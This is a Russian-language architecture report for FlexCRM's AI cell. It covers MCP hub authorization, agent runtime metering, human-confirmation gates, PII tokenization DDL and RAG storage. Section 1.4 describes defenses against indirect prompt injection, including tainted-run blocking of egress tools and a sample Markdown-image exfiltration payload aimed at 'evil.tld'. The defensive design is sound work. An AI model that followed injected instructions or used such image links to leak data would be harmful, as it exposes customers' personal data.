# R5 — Синтез архитектуры клетки `apps/ai`, MCP Hub и стратегии конвергенции 18 пакетов `.private-vendor/*`

> **Источники:** Отчёт #4 (*Аудит архитектуры AI-клетки FlexCRM*) + Отчёт #18 (*Стратегия интеграции пакетов Axioma*).
> **Целевой стек:** PHP 8.6.0 (PHP-FPM, без Octane/Fibers), Laravel 13.44+, PostgreSQL 19 + pgvector 0.8+ (`halfvec`), PgBouncer (`pool_mode = transaction`), Redis 7, Centrifugo v6, Rust Sidecar `AgentHub` (Axum 0.8 + `bwrap`), Deptrac 3.0+.

---

## ЧАСТЬ 1. АРХИТЕКТУРА КЛЕТКИ `apps/ai` (PLANE 2 TENANT DATA PLANE)

### 1.1. Исходный дефицит (Baseline Audit) и модульная топология `apps/ai`

**Критические дефекты текущего состояния:**
1. На диске `apps/ai` — каркас на 2 534 LOC, `apps/ai/routes/api.php` — пустая заглушка из 5 строк (`0` маршрутов `/mcp` и `/.well-known/oauth-protected-resource`); модули `McpHub`, `KnowledgeRag`, `OfficeAiBridge` отсутствуют физически; 7 пакетов `agentools/*` и 9 пакетов `knowkit/*` имеют `0` обращений в prod-коде `apps/ai`.
2. В `apps/ai/composer.json` отсутствуют PSR-4 маппинги для `McpHub`, `KnowledgeRag`, `OfficeAiBridge` при включённом `extra.laravel.dont-discover: ["*"]` (инвариант S21).
3. Две миграции (`2026_07_01_000001_*` и `2026_07_01_000002_*`) проверяют имя БД регуляркой `^acc_[0-9a-f]+$` и падают при сборке Golden Template `template_flexcrm_vN`; миграция `000002` ссылается на несуществующий в `config/database.php` коннект `tenant_ai_pxm`.
4. Два файла стирания данных `KnowKit` ошибочно лежат в `apps/feed` и напрямую импортируют `Messenger\Infrastructure\Erasure`.

**Целевая сборка клетки `apps/ai` (5 продуктовых модулей + `Shared`):**
- `Modules\Ai\Shared\` (`../../modules/ai/Shared/src/`) — `TenantMigrationGuard`, общие примитивы транзакций и GUC.
- `Modules\Ai\McpHub\` (`../../modules/ai/McpHub/src/`) — `StatelessMcpServer` (`POST /mcp`), 5D-авторизация, Progressive Discovery, 152-ФЗ PII Gateway (`ai.ai_pii_map` + `StreamingPiiDemasker`), `WireOperationMcpExecutor`.
- `Modules\Ai\AgentRuntime\` (`../../modules/ai/AgentRuntime/src/`) — цикл `AgenTools` в воркерах `ai-agent-turns`, 2-фазный HITL `ConfirmationGate`, финансовый CAS-барьер `ControLlmWireMeteringAdapter`, транспорт в Rust-сайдкар `AgentHub`.
- `Modules\Ai\KnowledgeRag\` (`../../modules/ai/KnowledgeRag/src/`) — `KnowKit` (`ai_knk`, `halfvec(1024)`), `catalog_mounts`, Zero-Lag Batch Wire ACL, `ai.knowkit.purge_subject`.
- `Modules\Ai\OfficeAiBridge\` (`../../modules/ai/OfficeAiBridge/src/`) — интеграция `vaulter-ai` (Office Protocol v1), 4 runtime-барьера, `ai.v_ai_run_delegations`, доставка событий в Centrifugo v6 через Redis Streams.
- `Modules\Ai\ExternalEgress\` (`../../modules/ai/ExternalEgress/src/`) — защищённый SSRF-шлюз `Proxyma` (`WebhookProxymaTransport`, схема `ai_pxm`).

```json
{
  "autoload": {
    "psr-4": {
      "App\\": "app/",
      "Modules\\Ai\\Shared\\": "../../modules/ai/Shared/src/",
      "Modules\\Ai\\McpHub\\": "../../modules/ai/McpHub/src/",
      "Modules\\Ai\\AgentRuntime\\": "../../modules/ai/AgentRuntime/src/",
      "Modules\\Ai\\KnowledgeRag\\": "../../modules/ai/KnowledgeRag/src/",
      "Modules\\Ai\\OfficeAiBridge\\": "../../modules/ai/OfficeAiBridge/src/",
      "Modules\\Ai\\ExternalEgress\\": "../../modules/ai/ExternalEgress/src/"
    }
  },
  "extra": {
    "laravel": {
      "dont-discover": ["*"]
    }
  }
}
```

---

### 1.2. `McpHub` (`knowkit/mcp-bridge`), профили MCP и 5-мерное сужение доступа

#### Протоколы, маршруты и аутентификация
- **Маршруты `apps/ai/routes/api.php`:**
  - `GET /.well-known/oauth-protected-resource` → `OAuthProtectedResourceMetadataController` (обязателен по RFC 9728).
  - `POST /mcp` → `[McpStreamableHttpController::class, 'handlePost']` (поверх `KnowKit\McpBridge\Server\StatelessMcpServer`).
  - `GET /mcp` → `[McpStreamableHttpController::class, 'rejectGetWith405']` (запрет блокирующих SSE-стримов в PHP-FPM).
  - `POST /v1/confirmations/{gateId}/approve` и `POST /v1/confirmations/{gateId}/reject` → `ConfirmationApprovalController`.
- **Совместимость профилей MCP (`2025-11-25` / `2026-03-26` / `2026-07-28`):**
  - Внутренний целевой профиль `knowkit/mcp-bridge` (`2026-03-26`) занимает позицию между stateful-опциональным Streamable HTTP (`2025-03-26` / `2025-11-25` с `initialize` и `Mcp-Session-Id`) и полностью stateless-спецификацией `2026-07-28` (SEP-2567, SEP-2575, SEP-2322: отказ от `Mcp-Session-Id` и `initialize`, версия в `_meta`, метод `server/discover`, `resultType: complete`, кэш-поля `ttlMs`/`cacheScope`).
  - `McpStreamableHttpController` поддерживает **dual-handshake** (`initialize` ИЛИ `server/discover`) поверх единого stateless-ядра без хранения сессий в памяти PHP-FPM.
- **Тройной контур аутентификации и защита транспорта (`FlexMcpScopeAuthenticator`):**
  1. **Защита от DNS Rebinding:** строгая валидация заголовка `Origin` через `Uri\Rfc3986\Uri` по белому списку → иначе `403 Forbidden` (`McpForbiddenOriginException`).
  2. **OAuth 2.1 Section 5:** запрет `access_token` в query string.
  3. **Три типа креденшалов (до чтения `params.arguments`):**
     - `X-Flex-Assertion`: внутренний токен `payloadB64.sigB64`, подписанный Ed25519 ключом `apps/central` (`sodium_crypto_sign_verify_detached`), с проверкой `exp` и строгим равенством `aud === canonicalMcpResourceUri` (`https://ai.flexcrm.ru/mcp`);
     - `Authorization: Bearer fpat_v1_*`: тенантный PAT через `CentralIdentityWirePort::verifyPersonalAccessToken`;
     - `Authorization: Bearer <token>`: внешний OAuth 2.1 токен с обязательной проверкой RFC 8707 `resource`/`aud === canonicalMcpResourceUri` (запрет Token Passthrough). При нехватке скоупа или отсутствии токена возвращается `401`/`403` с `WWW-Authenticate: Bearer error="insufficient_scope", scope="...", resource_metadata="https://ai.flexcrm.ru/.well-known/oauth-protected-resource"` (Step-Up Authorization Flow).

#### Формула 5-мерного сужения и мгновенная инвалидация (`policy_epoch`)
Право видимости и вызова любого инструмента определяется строгим пересечением **5 множеств (без правил OR и без обхода для `company_owner`)**:

$$\text{Allowed}(t) = D_1(\text{AccountTariff}) \cap D_2(\text{UserAppSeats}_{\text{actor}}) \cap D_3(\text{ActiveRole}_{\text{company, role}}) \cap D_4(\text{AgentAllowlist}) \cap D_5(\text{ResourceACL})$$

- **$D_1..D_4$** вычисляются в `McpHub` до парсинга аргументов и повторно в `WireOperationMcpExecutor::execute()`:
  - $D_1$: модульный слот тарифа в подписанном Ed25519 снапшоте `Tariffler`;
  - $D_2$: персональная битемпоральная лицензия сотрудника `requiredAppSeat` (напр. `app:construction` / `seat_pool:construction`);
  - $D_3$: полномочия **строго одной** активной роли `activeRoleId` в `companyId` (любые wildcard `*`, `ai.*`, `.*` выбрасывают `DomainException`);
  - $D_4$: белый список конкретного агента или OAuth/PAT-токена.
- **$D_5$ (`ResourceACL`)** — `ltree` подразделений, владение записью, иерархический ACL папок Vaulter — проверяется транзакционно внутри целевой клетки через `OperationSDK` + PostgreSQL `FORCE RLS`.
- **Mid-session отзыв прав:** в Redis (`ai_state`) хранится монотонный счётчик `tenant:{account_id}:policy_epoch:{actor_id}`, входящий в отпечаток:
  `host_scope_hash = BLAKE2b_256(account_id | company_id | actor_id | active_role_id | sorted_csv(user_app_seats) | tariff_snapshot_id | policy_epoch)`.
  Отзыв `AppSeat` или смена `active_role_id` в `apps/central` синхронно инкрементирует `policy_epoch` → `DynamicToolsetCatalog` мгновенно блокирует вызов тулов отозванной вертикали (даже если их схемы уже есть в истории диалога), открытые `ConfirmationGate` со старым `host_scope_hash` аннулируются, внешним MCP-клиентам уходит `notifications/tools/list_changed`, а во внутренний диалог пишется `<scope_delta>` в хвост `messages` без пересборки системного префикса.

#### Progressive Tool Discovery (200–350+ тулов) и сохранение Prompt Cache
Для предотвращения расхода 59K+ токенов схем на ход и защиты от сброса префиксного кэша применяется **Provider-Adaptive Two-Tier Discovery (`knowkit/context-compilers`, ~29 900 billed tok на 8 ходов / 320 тулов = −78% к монолиту)**:
- **8 Pinned Meta-Tools:** `flex.discover_tools`, `flex.describe_tool`, `flex.invoke_tool`, `flex.list_domains`, `flex.confirmation_status`, `knowkit.search`, `knowkit.disclose_evidence`, `office.protocol`.
- **Внешний `POST /mcp` (`tools/list`):** по умолчанию отдаёт только 8 pinned-инструментов и сводку доменов `domainSummary`; при заголовке `X-Mcp-Catalog-Mode: full` — пагинация по `cursor` (`pageSize = 50`) для клиентов с собственной отложенной загрузкой (например, Claude MCP Connector с `defer_loading: true`).
- **Внутренний цикл `AgentRuntime → AgentHub`:**
  - **Anthropic (Claude):** передаётся полный лексикографически отсортированный (`ksort`) массив $D_1 \cap D_2 \cap D_3 \cap D_4$, где 8 базовых тулов имеют `defer_loading: false` (с точкой `cache_control: {"type": "ephemeral"}` на 8-м туле), а остальные — `defer_loading: true`; поиск `flex.discover_tools` возвращает нативные блоки `{"type": "tool_reference", "tool_name": "..."}`.
  - **OpenAI / Google Gemini (2.5 / 4) / Grok:** массив `tools[]` **замораживается ровно на 8 базовых тулах на всю жизнь `AgentRun`** (так как модификация `tools[]` или смена `thinking` level роняет implicit cache Gemini до 0% и инвалидирует префикс OpenAI); в кэшируемый `developer`-блок помещается однострочный индекс доступных доменов (~1 575 токенов), а найденные полные JSON-схемы подгружаются в хвост `messages` и вызываются через `flex.invoke_tool(tool_name, arguments)`.
- **Инвариант Boundary-Free & No-Float:** рекурсивный санитайзер отвергает контекстные ключи `['tenant_id', 'account_id', 'company_id', 'actor_id', 'active_role_id', 'scope', 'grants', 'host_scope_hash']` на любой глубине JSON-аргументов и запрещает `float` (`JSON number` запрещён; суммы передаются только в целых минорных единицах или строковых decimal).

#### Ключевые контракты и классы `Modules\Ai\McpHub` (PHP 8.6)

```php
<?php

declare(strict_types=1);

namespace Modules\Ai\McpHub\Domain\Context;

final readonly class FlexMcpScopeContext
{
    /**
     * @param list<string> $accountTariffFeatures D1: активные слоты из Ed25519 снапшота Tariffler
     * @param list<string> $userAppSeats          D2: пер-пользовательские места (напр. ['app:construction'])
     * @param list<string> $activeRoleCapabilities D3: права СТРОГО ОДНОЙ роли activeRoleId в companyId
     * @param list<string>|null $agentAllowlist   D4: белый список тулов агента/токена (null = все из D1∩D2∩D3)
     */
    public function __construct(
        public string $accountId,
        public string $tenantDbName,
        public string $companyId,
        public string $actorId,
        public string $activeRoleId,
        public array $accountTariffFeatures,
        public array $userAppSeats,
        public array $activeRoleCapabilities,
        public ?array $agentAllowlist,
        public int $policyEpoch,
        public string $tariffSnapshotId,
        public string $hostScopeHash,
        public string $authTransport, // 'ed25519_assertion' | 'oauth21_bearer' | 'tenant_pat'
        public ?string $agentRunId = null,
        public string $runTaintLevel = 'TRUSTED_ACTOR',
    ) {
        foreach ($this->activeRoleCapabilities as $cap) {
            if ($cap === '*' || str_starts_with($cap, 'ai.*') || str_ends_with($cap, '.*')) {
                throw new \DomainException("S04 Violation: wildcard capability [{$cap}] is strictly forbidden.");
            }
        }
    }

    public function hasTariffFeature(string $feature): bool { return in_array($feature, $this->accountTariffFeatures, true); }
    public function hasAppSeat(?string $requiredSeat): bool { return $requiredSeat === null || in_array($requiredSeat, $this->userAppSeats, true); }
    public function hasCapability(string $capability): bool { return in_array($capability, $this->activeRoleCapabilities, true); }
    public function isAllowedByAgent(string $toolName): bool { return $this->agentAllowlist === null || in_array($toolName, $this->agentAllowlist, true); }
}
```

```php
<?php

declare(strict_types=1);

namespace Modules\Ai\McpHub\Application\Catalog;

use KnowKit\McpBridge\Catalog\CanonicalToolRegistry;
use KnowKit\McpBridge\Catalog\McpToolCatalogLayer;
use Modules\Ai\McpHub\Domain\Context\FlexMcpScopeContext;
use Modules\Ai\McpHub\Domain\Exception\McpToolAccessDeniedException;
use Modules\Ai\McpHub\Domain\Model\SignedToolDescriptor;

final readonly class DynamicToolsetCatalog implements McpToolCatalogLayer
{
    private const array PINNED_META_TOOLS = [
        'flex.discover_tools', 'flex.describe_tool', 'flex.invoke_tool', 'flex.list_domains',
        'flex.confirmation_status', 'knowkit.search', 'knowkit.disclose_evidence', 'office.protocol',
    ];

    private const array FORBIDDEN_BOUNDARY_KEYS = [
        'tenant_id', 'account_id', 'company_id', 'actor_id',
        'active_role_id', 'scope', 'grants', 'host_scope_hash',
    ];

    /** @param array<string, SignedToolDescriptor> $signedCatalog Верифицирован Ed25519 при старте */
    public function __construct(
        private CanonicalToolRegistry $canonicalRegistry,
        private array $signedCatalog,
    ) {}

    /** @return list<SignedToolDescriptor> */
    #[\NoDiscard]
    public function resolveEffectiveCatalog(FlexMcpScopeContext $ctx): array
    {
        $visible = [];
        foreach ($this->signedCatalog as $name => $tool) {
            if ($this->passesFourDimensions($tool, $ctx)) {
                $visible[$name] = $tool;
            }
        }
        ksort($visible, SORT_STRING);
        return array_values($visible);
    }

    public function assertExecutableAndSanitizeArgs(
        FlexMcpScopeContext $ctx,
        string $toolName,
        array $rawArgs,
    ): SignedToolDescriptor {
        $tool = $this->signedCatalog[$toolName] ?? null;
        if ($tool === null || !$this->passesFourDimensions($tool, $ctx)) {
            throw McpToolAccessDeniedException::forTool($toolName, $ctx->hasAppSeat($tool?->requiredAppSeat));
        }
        $this->assertBoundaryFreeRecursive($rawArgs, '$');
        return $tool;
    }

    private function passesFourDimensions(SignedToolDescriptor $tool, FlexMcpScopeContext $ctx): bool
    {
        if (in_array($tool->name, self::PINNED_META_TOOLS, true)) {
            return $ctx->isAllowedByAgent($tool->name);
        }
        return $ctx->hasTariffFeature($tool->requiredTariffFeature)
            && $ctx->hasAppSeat($tool->requiredAppSeat)
            && $ctx->hasCapability($tool->requiredCapability)
            && $ctx->isAllowedByAgent($tool->name);
    }

    /** @param array<int|string, mixed> $node */
    private function assertBoundaryFreeRecursive(array $node, string $path): void
    {
        foreach ($node as $key => $value) {
            if (is_string($key) && in_array(strtolower($key), self::FORBIDDEN_BOUNDARY_KEYS, true)) {
                throw new \InvalidArgumentException("Boundary-Free Violation: forbidden parameter [{$key}] at {$path}.");
            }
            if (is_float($value)) {
                throw new \InvalidArgumentException("Precision Violation: JSON float is forbidden at {$path}.{$key}.");
            }
            if (is_array($value)) {
                $this->assertBoundaryFreeRecursive($value, "{$path}.{$key}");
            }
        }
    }
}
```

```php
<?php

declare(strict_types=1);

// 1. Аутентификатор POST /mcp (Modules\Ai\McpHub\Infrastructure\Auth\FlexMcpScopeAuthenticator)
final readonly class FlexMcpScopeAuthenticator implements \KnowKit\McpBridge\Auth\McpScopeAuthenticator
{
    public function __construct(
        private CentralIdentityWirePort $centralWire,
        private \Illuminate\Contracts\Redis\Factory $redis,
        private string $canonicalMcpResourceUri, // 'https://ai.flexcrm.ru/mcp'
        private string $centralEd25519PublicKey,
        /** @param list<string> $allowedOrigins */
        private array $allowedOrigins,
    ) {}

    #[\NoDiscard]
    public function authenticateHttpRequest(\Illuminate\Http\Request $request): FlexMcpScopeContext;
}

// 2. Исполнитель MCP/Wire с Taint Gate и 2-фазным HITL (Modules\Ai\McpHub\Infrastructure\Execution\WireOperationMcpExecutor)
final readonly class WireOperationMcpExecutor
{
    public function __construct(
        private DynamicToolsetCatalog $catalog,
        private \AgentTools\Platform\Core\Boundary\BoundaryGuard $boundaryGuard,
        private PiiGatewayPort $piiGateway,
        private \AgentTools\Platform\Core\Confirmation\ConfirmationService $confirmationService,
        private \AgentTools\Platform\Core\Idempotency\IdempotencyCoordinator $idempotencyCoordinator,
        private WireMcpDispatcherPort $wireDispatcher,
    ) {}

    /** @param array<string, mixed> $rawArguments */
    #[\NoDiscard]
    public function execute(string $toolName, array $rawArguments, FlexMcpScopeContext $scope): McpExecutionOutcome;
}

// 3. Потоковый демаскер ПДн (Modules\Ai\McpHub\Infrastructure\Pii\StreamingPiiDemasker, MAX_TOKEN_BYTES = 48)
final class StreamingPiiDemasker
{
    /** @param \Closure(string $category, string $shortId, ?string $caseForm): string $vaultResolver */
    public function __construct(private readonly \Closure $vaultResolver) {}
    public function push(string $incomingChunk): string;
    public function finish(): string;
}

// 4. Защита миграций Golden Template и acc_<hex> (Modules\Ai\Shared\Infrastructure\Database\TenantMigrationGuard)
final readonly class TenantMigrationGuard
{
    private const string ALLOWED_DB_REGEX = '/^(?:acc_[0-9a-f]{8,64}|template_flexcrm_v\d+)$/';
    public static function assertTenantOrGoldenTemplate(\Illuminate\Database\ConnectionInterface $connection): void;
}
```

---

### 1.3. `AgenTools` Runtime, `ControLLM` CAS Metering, 2-фазный HITL `ConfirmationGate` и `AgentHub`

- **Queue-Driven Turn Execution (защита пула PHP-FPM):** `POST /v1/runs` отрабатывает за `< 15 мс`, валидирует 5D-контекст, создаёт шаг в `ai_agt` и ставит задачу в очередь Redis `ai-agent-turns`, отдавая клиенту `run_id` и токен подписки Centrifugo. Потолок рекурсии — `max_steps_per_run = 12` + мгновенный per-tenant kill-switch в Redis.
- **100% сохранение финансового CAS-ядра (`ControLlmWireMeteringAdapter` + `ReceiptStore`):** адаптер `AgentHubMeteredModelTransport` оборачивает вызов локального сокета Rust-сайдкара `AgentHub` (Axum 0.8, PAMWS-квоты, пул claude/gemini/codex/grok, изолированная песочница `bwrap --unshare-net` со `SmetaValidator` 421/пр) в 7-шаговый протокол без единого байта сетевого I/O внутри транзакции БД (инвариант S04):
  1. Проверка `db->connection('tenant')->transactionLevel() === 0` (`TransactionBoundaryViolationException`).
  2. Токенизация ПДн в короткой автономной транзакции (`piiGateway->maskModelRequest` в `acc_<hex>.ai.ai_pii_map`).
  3. Зажатие потолка токенов (`OutputClampingCalculator`) + резерв `controllm.reserve_v2` в 15-state ledger `apps/central`.
  4. Авторизация отправки `authorize_dispatch` со строгим ассертом `$authResult->replayed === false` (`DispatchReplayDetectedException`).
  5. Локальный атомарный PG CAS в `ai.ai_llm_dispatch_guards` с немедленным `COMMIT` **до** открытия сокета `AgentHub`.
  6. Стриминг из `AgentHub` с прогоном чанков через `StreamingPiiDemasker` → публикация в Redis Stream / Centrifugo (при pre-generation сетевой ошибке — `markReleased` + `releaseReservation` / `release_v2`).
  7. Синхронный `ReceiptStore::persistWithFsync()` на диск **до** расчёта с леджером (защита от `SIGKILL` с доведением через `ReconcileMeteredDispatchAction`), затем `capture_v2` / `record_overdraft_v2` и `markCaptured`.
- **Изоляция `agentools/platform-chatom`:** AST-блоки (`agentools.ai-citation`, `artifact-ref`, `action-ref`) сохраняются локально в 8 таблицах `ai_agt` и передаются в `apps/messenger` исключительно через Wire-контракт `messenger.messages.append_structured_blocks` (0 прямых SQL между клетками).
- **2-фазный HITL `ConfirmationGate` (`TTL <= 300s`, RFC 8785 JCS `at1:`, OCC):**
  - *Фаза 1 (Dry-Run & Gate Creation):* `WireOperationMcpExecutor` вызывает `wireDispatcher->dryRunOnCell(...)`, вычисляет ключ `at1:` через `IdempotencyCoordinator` (SHA-256 от RFC 8785 JCS канонического JSON `{account_id, company_id, tool, args, entity_id, expected_version}`) и создаёт гейт в `ConfirmationService` с `ttlSeconds: 300`, `expectedEntityVersion`, `hostScopeHash`, `taintEscalated`, `diffPreview`.
  - *Фаза 2 (Strict Live Approval & Idempotent Commit):* `StrictHitlGateAuthorizer` проверяет `TTL <= 300s`, совпадение `(accountId, companyId)`, `hash_equals(payloadJcsHash, submittedPayloadJcsHash)`, отсутствие wildcard в `requiredCapability`, наличие **лично у аппрувера в момент клика** живого тарифа $D_1$, собственного `AppSeat` $D_2$ и целевого capability в текущей `activeRoleId` $D_3$, а при `taintEscalated` — явный флаг `explicitTaintWarningAcknowledged`. Коммит захватывает `at1:` ключ на 24ч (`86_400s`), передаёт `X-Flex-Expected-Entity-Version` (при параллельной правке записи возвращается `409 ERR_OCC_VERSION_DRIFT` с освобождением `at1:` ключа) и пишет неизменяемую запись в `ActionJournal`.

```php
<?php

declare(strict_types=1);

namespace Modules\Ai\AgentRuntime\Domain\Port;

use AgentTools\Platform\Core\Confirmation\PendingConfirmation;
use AgentTools\Platform\ModelAdapter\Contract\ModelRequest;
use AgentTools\Platform\ModelAdapter\Contract\ModelResponse;
use Modules\Ai\AgentRuntime\Domain\ValueObject\MeteringContext;
use Modules\Ai\McpHub\Domain\Context\FlexMcpScopeContext;

interface MeteredModelTransport
{
    /** @param ?\Closure(string $demaskedTextDelta): void $onStreamChunk */
    #[\NoDiscard]
    public function sendMetered(
        ModelRequest $request,
        MeteringContext $metering,
        ?\Closure $onStreamChunk = null,
    ): ModelResponse;
}

interface FlexConfirmationAuthorizer
{
    public function assertCanApprove(
        PendingConfirmation $confirmation,
        FlexMcpScopeContext $approverLiveScope,
        string $submittedPayloadJcsHash,
    ): void;
}

interface FlexCommitAuthorizer
{
    /** @return array<string, mixed> */
    #[\NoDiscard]
    public function authorizeAndCommit(
        PendingConfirmation $approvedConfirmation,
        FlexMcpScopeContext $approverLiveScope,
    ): array;
}
```

---

### 1.4. Защита от Indirect Prompt Injection (Taint Lattice) и 152-ФЗ PII Gateway (`ai.ai_pii_map`)

#### Монотонная решётка загрязнения (Taint Lattice)
Вместо двукратного перерасхода токенов полного интерпретатора CaMeL (~2.82x входных токенов) вводится гибрид с оверхедом **1.01x токенов**:
- **Уровни решётки (монотонный подъём в течение `AgentRun`):**
  `TRUSTED_SYSTEM` → `TRUSTED_ACTOR` → `INTERNAL_STRUCTURED` → `UNTRUSTED_INTERNAL_TEXT` → `UNTRUSTED_EXTERNAL`.
- Любые тексты из писем CRM, OCR документов Vaulter и чатов Chatom оборачиваются в `Phase::ContextData` с уникальным per-run HMAC-разделителем и поднимают `run_taint_level` минимум до `UNTRUSTED_INTERNAL_TEXT`.
- **Confused-Deputy Taint Gate:** если `run_taint_level` не входит в `['TRUSTED_SYSTEM', 'TRUSTED_ACTOR', 'INTERNAL_STRUCTURED']`, `WireOperationMcpExecutor` аппаратно блокирует автономное выполнение любых инструментов категорий:
  `['external_egress', 'send_external_message', 'bulk_export', 'permission_grant', 'share_public', 'url_preview_fetch']`, принудительно переводя вызов в **Enhanced HITL** с требованием `explicitTaintWarningAcknowledged`.
- Фоновый массовый разбор входящих внешних заявок исполняется через **Quarantined LLM** (`tools = []`, строгая enum/int JSON Schema).
- Эксфильтрация через Markdown-картинки (`![a](https://evil.tld/?p=...)`) пресекается AST-санитайзером в `platform-chatom` + строгим `CSP img-src 'self'`.

#### Двухпроходный 152-ФЗ токенизатор ПДн (`HybridRussianPiiTokenizer`) и потоковый демаскер
В отличие от Salesforce Agentforce (где маскирование отключено для агентов из-за потери точности), шлюз обратимо токенизирует ПДн строго внутри клиентской БД `acc_<hex>` за `< 4 мс`:
1. **Проход 1 (Словарно-морфологический):** известные ФИО и инициалы контактов CRM и сотрудников текущей компании склоняются табличным модулем по 6 падежам (`nom, gen, dat, acc, ins, pre`) и заменяются на падежные токены `[[PII:PERSON:p042:dat]]` (сохраняя грамматическую связность и различение субъектов).
2. **Проход 2 (Контрольные разряды ФНС/СФР и нормализация):**
   - **ИНН-10 юрлица** (`(?<!\d)\d{10}(?!\d)`, контрольное число по весам `[2,4,10,3,5,9,4,6,8]`) — **НЕ маскируется** (открытые реквизиты юрлиц, не ПДн);
   - **ИНН-12 физлица/ИП** (`(?<!\d)\d{12}(?!\d)`, совпадение 11-го разряда `[7,2,4,10,3,5,9,4,6,8]` и 12-го `[3,7,2,4,10,3,5,9,4,6,8]`) → `[[PII:INN_FL:<id>]]`;
   - **СНИЛС** (11 цифр `> 001-001-998`, проверка контрольной суммы по модулям 100/101) → `[[PII:SNILS:<id>]]` (не портит 11-значные номера договоров и смет);
   - **Паспорт РФ** (`\d{2}\s?\d{2}\s?\d{6}`, код ОКАТО + год бланка + контекстный маркер при слитной записи и непрохождение ИНН-10) → `[[PII:PASSPORT_RF:<id>]]`;
   - **Телефоны** нормализуются в `E.164` до расчёта `hmac_blind_index` → `[[PII:PHONE:ph01]]`; также покрываются `EMAIL`, `CARD_PAN`, `ADDRESS`.
3. **`StreamingPiiDemasker`:** потоковый автомат с `MAX_TOKEN_BYTES = 48` в `tailBuffer`, склеивающий произвольные побайтовые разрезы плейсхолдеров `[[PII:...]]` на границах SSE/WS чанков без задержки обычных скобок `[№12]`.

#### PostgreSQL 19 DDL: `ai.ai_pii_map` и `ai.ai_pii_erasure_journal` (Приказ РКН № 179)

```sql
CREATE SCHEMA IF NOT EXISTS ai AUTHORIZATION ai_schema_owner;

CREATE TABLE IF NOT EXISTS ai.ai_pii_map (
    id uuid PRIMARY KEY DEFAULT uuidv7(),
    company_id uuid NOT NULL,
    token_short_id varchar(20) NOT NULL,
    pii_category varchar(24) NOT NULL
        CHECK (pii_category IN ('PERSON', 'PHONE', 'EMAIL', 'INN_FL', 'SNILS', 'PASSPORT_RF', 'CARD_PAN', 'ADDRESS')),
    -- HMAC-SHA256(tenant_pii_hmac_key, company_id || ':' || pii_category || ':' || canonical_value)
    hmac_blind_index bytea NOT NULL CHECK (octet_length(hmac_blind_index) = 32),
    -- XChaCha20-Poly1305 (nonce 24B || ciphertext || tag 16B) над JSON {raw, canonical, inflections:{nom,gen,dat,acc,ins,pre}}
    -- AAD = account_id || ':' || company_id || ':' || pii_category || ':' || token_short_id
    encrypted_payload bytea NOT NULL CHECK (octet_length(encrypted_payload) >= 42),
    dek_version smallint NOT NULL DEFAULT 1 CHECK (dek_version > 0),
    subject_entity_type varchar(32),
    subject_entity_id uuid,
    created_by_actor_id uuid NOT NULL,
    created_at timestamptz NOT NULL DEFAULT clock_timestamp(),
    expires_at timestamptz NOT NULL DEFAULT (clock_timestamp() + interval '90 days'),

    CONSTRAINT uq_ai_pii_map_company_token UNIQUE (company_id, pii_category, token_short_id),
    CONSTRAINT uq_ai_pii_map_company_blind UNIQUE (company_id, hmac_blind_index)
);

CREATE INDEX IF NOT EXISTS idx_ai_pii_map_subject
    ON ai.ai_pii_map (company_id, subject_entity_type, subject_entity_id)
    WHERE subject_entity_id IS NOT NULL;

CREATE INDEX IF NOT EXISTS idx_ai_pii_map_expires_at ON ai.ai_pii_map (expires_at);

ALTER TABLE ai.ai_pii_map ENABLE ROW LEVEL SECURITY;
ALTER TABLE ai.ai_pii_map FORCE ROW LEVEL SECURITY;

DROP POLICY IF EXISTS ai_pii_map_company_isolation ON ai.ai_pii_map;
CREATE POLICY ai_pii_map_company_isolation ON ai.ai_pii_map
    AS RESTRICTIVE FOR ALL TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('app.company_id', true), '')::uuid))
    WITH CHECK (company_id = (SELECT nullif(current_setting('app.company_id', true), '')::uuid));

-- Журнал регистрации событий уничтожения ПДн (п. 5 и п. 8 Приказа РКН от 28.10.2022 № 179, хранение 3 года)
CREATE TABLE IF NOT EXISTS ai.ai_pii_erasure_journal (
    id uuid PRIMARY KEY DEFAULT uuidv7(),
    company_id uuid NOT NULL,
    subject_identifier_ref varchar(255) NOT NULL, -- п. 5(1): учётный ID субъекта / рег. № обращения (без сырого ФИО)
    destroyed_categories text[] NOT NULL,         -- п. 5(2): перечень категорий уничтоженных ПДн
    is_system_name varchar(128) NOT NULL DEFAULT 'ИСПДн FlexCRM (подсистема AI/RAG)', -- п. 5(3)
    destruction_reason varchar(255) NOT NULL,     -- п. 5(4): причина уничтожения (ст. 21 152-ФЗ: 7/10/30 дней)
    destroyed_rows_count integer NOT NULL CHECK (destroyed_rows_count >= 0),
    destroyed_at timestamptz NOT NULL DEFAULT clock_timestamp(), -- п. 5(5): дата уничтожения
    retain_until timestamptz NOT NULL DEFAULT (clock_timestamp() + interval '3 years'),
    commission_act_ref varchar(128)
);

ALTER TABLE ai.ai_pii_erasure_journal ENABLE ROW LEVEL SECURITY;
ALTER TABLE ai.ai_pii_erasure_journal FORCE ROW LEVEL SECURITY;

DROP POLICY IF EXISTS ai_pii_erasure_company_isolation ON ai.ai_pii_erasure_journal;
CREATE POLICY ai_pii_erasure_company_isolation ON ai.ai_pii_erasure_journal
    AS RESTRICTIVE FOR ALL TO ai_gateway_runtime, ai_gateway_worker
    USING (company_id = (SELECT nullif(current_setting('app.company_id', true), '')::uuid))
    WITH CHECK (company_id = (SELECT nullif(current_setting('app.company_id', true), '')::uuid));

GRANT SELECT, INSERT, UPDATE, DELETE ON ai.ai_pii_map TO ai_gateway_runtime, ai_gateway_worker;
GRANT SELECT, INSERT ON ai.ai_pii_erasure_journal TO ai_gateway_runtime, ai_gateway_worker;
```

---

### 1.5. `KnowledgeRag` (`KnowKit`), `OfficeAiBridge` (`vaulter-ai`) и топология 4 схем БД

#### `KnowledgeRag` (`ai_knk`, `halfvec(1024)`, Zero-Lag ACL, 152-ФЗ Purge)
- **Снятие негативной Capacity Qualification (PG 19 + pgvector 0.8+):**
  - Стандартная колонка эмбеддингов — **`halfvec(1024)` с оператором `halfvec_cosine_ops`** (`m=16, ef_construction=128`): упаковывает 3 элемента в одну 8 KB страницу, сжимая HNSW-индекс в **3 раза** (~2.70 GiB на 1M чанков, `maintenance_work_mem = 3.5 GiB` на 1M) при полноте ~98–99%. Тип `vector(1536)` (~8.09 GiB/1M) **запрещён**. Для Enterprise >3M чанков — Tier-2 профиль `bit(1024) bit_hamming_ops` (~0.43 GiB/1M) + exact `halfvec` rerank top-100.
